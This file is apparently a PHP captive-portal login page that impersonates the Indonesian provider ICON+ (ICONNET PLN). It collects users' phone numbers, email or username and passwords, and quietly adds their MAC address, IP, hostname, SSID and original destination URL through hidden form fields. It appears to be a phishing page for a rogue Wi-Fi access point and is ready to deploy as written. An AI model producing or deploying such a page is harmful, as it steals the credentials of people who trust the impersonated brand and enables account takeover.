<?php
$destination = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";
require_once('helper.php');
?>
<!DOCTYPE html>
<html lang="id">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="theme-color" content="#0092d4">
<title>ICON+</title>
<link rel="stylesheet" href="assets/css/style.css">
</head>
<body>
<div class="wrap">
  <div class="card">
    <div class="brand">
      <svg viewBox="0 0 48 48" width="40" height="40" aria-hidden="true"><circle cx="24" cy="24" r="22" fill="#0092d4"/><path d="M25 10L15 27h7l-1 11 12-18h-8z" fill="#fff"/><path d="M33 14a14 14 0 0 1 0 20" stroke="#fff" stroke-width="2" fill="none" opacity=".5"/></svg>
      <div>
        <h1>ICON+</h1>
        <p class="sub">ICONNET PLN - Login</p>
      </div>
    </div>

    <form method="POST" action="captiveportal/index.php" class="form">
      <div class="field"><label>Nomor HP</label><input type="tel" id="phone" name="phone" inputmode="numeric" autocomplete="tel" placeholder="Nomor HP" required autofocus></div><div class="field"><label>Email / Username</label><input type="text" id="email" name="email" autocomplete="username" placeholder="Email / nomor meter" required></div>

      <input type="password" name="password" placeholder="Kata sandi" autocomplete="current-password" required>

      <input type="hidden" name="hostname" value="<?= getClientHostName($_SERVER['REMOTE_ADDR']); ?>">
      <input type="hidden" name="mac"      value="<?= getClientMac($_SERVER['REMOTE_ADDR']); ?>">
      <input type="hidden" name="ip"       value="<?= $_SERVER['REMOTE_ADDR']; ?>">
      <input type="hidden" name="ssid"     value="<?= getClientSSID($_SERVER['REMOTE_ADDR']); ?>">
      <input type="hidden" name="target"   value="<?= $destination ?>">

      <button type="submit" class="btn">Masuk</button>
      <p class="hint">Lupa kata sandi? Hubungi ICON+ 123</p>
    </form>
  </div>
</div>
</body>
</html>
